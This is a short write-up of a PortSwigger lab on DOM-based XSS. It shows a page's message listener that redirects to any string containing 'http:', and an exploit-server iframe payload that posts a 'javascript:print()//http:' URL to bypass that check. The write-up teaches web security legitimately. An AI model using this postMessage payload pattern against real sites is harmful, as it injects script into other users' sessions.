## Lab: DOM XSS using web messages and a JavaScript URL
[Link here](https://portswigger.net/web-security/dom-based/controlling-the-web-message-source/lab-dom-xss-using-web-messages-and-a-javascript-url)

### Goal
Call `print()` exploiting existing `JS` code in `DOM`

### Steps
1. Page contains function
```js
window.addEventListener('message', function(e) {
    var url = e.data;
    if (url.indexOf('http:') > -1 || url.indexOf('https:') > -1) {
        location.href = url;
    }
}, false);
```
2. Use Exploit Server to craft
```html
<iframe src="https://YOUR-LAB-ID.web-security-academy.net/" onload="this.contentWindow.postMessage('javascript:print()//http:','*')">
```

Where:
```js
this.contentWindow.postMessage
```
is part of `<iframe>` communication to send info to internal window where content is loaded

`'*'` means `any domain` for `targetOrigin`:
```js
window.postMessage(message, targetOrigin);
```

Now:
```js
window.addEventListener('message'
```
exists for real legitimate use cases where `<iframe>` can introduce new functionalities.